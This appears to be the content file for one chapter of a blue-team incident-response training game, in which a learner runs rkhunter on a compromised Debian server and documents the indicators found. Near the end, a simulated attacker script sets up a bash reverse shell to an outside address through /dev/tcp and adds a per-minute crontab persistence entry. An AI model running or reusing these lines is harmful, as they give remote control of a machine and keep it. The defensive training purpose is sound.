### Story "Blue Team", chapter Investigation: incident response on a machine that
### was attacked. The attacker is fictitious; the logs, tools and paths are
### those of a real Debian server.

chapter-blue-team-investigation = Investigation
    .summary = Run rkhunter on the touched machine, look at its warnings with your own eyes, and write the investigation notes.

## Chapter 2: Investigation
blue-team-investigation-welcome-txt = 
  =================================================================================
  BLUE TEAM OPERATION - INCIDENT INVESTIGATION
  =================================================================================
  
  Based on your log analysis, there is strong evidence of a compromise.
  Now you need to perform a thorough investigation of the system.
  
  Use rkhunter to check for:
  - Rootkits
  - Suspicious files
  - Unauthorized user accounts
  - Modified system binaries
  - Suspicious network connections
  
  Run rkhunter as root to perform a comprehensive scan.
  
  =================================================================================

blue-team-investigation = Investigation
    .summary = Use rkhunter to investigate the system for rootkits, malware, and other indicators of compromise.

blue-team-investigation-welcome = 
  You are in the investigation phase. Use rkhunter to perform a comprehensive
  scan of the system for indicators of compromise.
  
  Steps:
  1. Run rkhunter as root: sudo rkhunter --check
  2. Review the scan results
  3. Investigate any warnings or suspicious findings
  4. Document your investigation in scan-results.md

blue-team-investigation-hint-1 = Run rkhunter scan: sudo rkhunter --check

blue-team-investigation-hint-2 = Check for suspicious files: ls -la /tmp/

blue-team-investigation-hint-3 = Check for suspicious users: grep hacker /etc/passwd

blue-team-investigation-step-welcome = Welcome to investigation phase

blue-team-investigation-step-run-scan = Run rkhunter scan

blue-team-investigation-step-analyze-results = Analyze the scan results

blue-team-investigation-step-document = Document investigation findings

blue-team-investigation-step-end = Investigation complete

blue-team-investigation-step-welcome-ok = Investigation phase started.

blue-team-investigation-step-run-scan-ok = You have run the rkhunter scan.

blue-team-investigation-step-analyze-results-ok = You have analyzed the results.

blue-team-investigation-step-document-ok = You have documented your findings.

blue-team-investigation-step-end-ok = Investigation complete!

blue-team-investigation-debrief = 
  Investigation Phase Complete
  ==============================
  
  You have successfully completed the investigation phase. You should have:
  
  1. Run rkhunter as root
  2. Reviewed the scan results which identified:
     - Root login allowed in SSH configuration
     - Suspicious process: /tmp/.malicious_script.sh
     - Suspicious file: /tmp/.hacker
     - Suspicious user account: hacker
     - Suspicious listening port: 31337 (backdoor)
  3. Documented your investigation findings
  
  The rkhunter scan confirmed that the system has been compromised with:
  - A backdoor installed on port 31337
  - A malicious user account (hacker)
  - Suspicious files in /tmp/
  - A malicious cron job
  
  In the next phase, you will take steps to contain the threat and
  prevent further damage.

blue-team-scan-results-md = 
  # RKHunter Scan Results
  
  ## Scan Summary
  - Date: {{date}}
  - Analyst: {{user}}
  - System: blueshield.internal (192.0.2.32)
  
  ## Findings
  
  ### Warnings      [[List all warning findings from rkhunter scan]]
  ### Suspicious Items      [[List all suspicious findings from rkhunter scan]]
  ### Clean Items      [[List all clean findings from rkhunter scan]]
  ## Analysis      [[Analyze the findings and their significance]]
  ## Recommendations    [[Provide recommendations based on findings]]

blue-team-hacker-file = 
  This file was created by an attacker.
  It contains malicious scripts and tools.
  
  WARNING: This is a simulated malicious file for educational purposes only.

blue-team-malicious-script = 
  #!/bin/bash
  # Malicious script installed by attacker
  
  # Reverse shell to attacker's system
  bash -i >& /dev/tcp/198.51.100.5/4444 0>&1
  
  # Persistence mechanism
  echo "* * * * * /tmp/.malicious_script.sh" | crontab -
  
  # WARNING: This is a simulated malicious script for educational purposes only.

blue-team-investigation-event-run-scan = The rkhunter scan ran (simulated).

blue-team-investigation-event-analyze-results = You checked the system around the scan's findings.

blue-team-investigation-event-document = The scan's findings are written down.
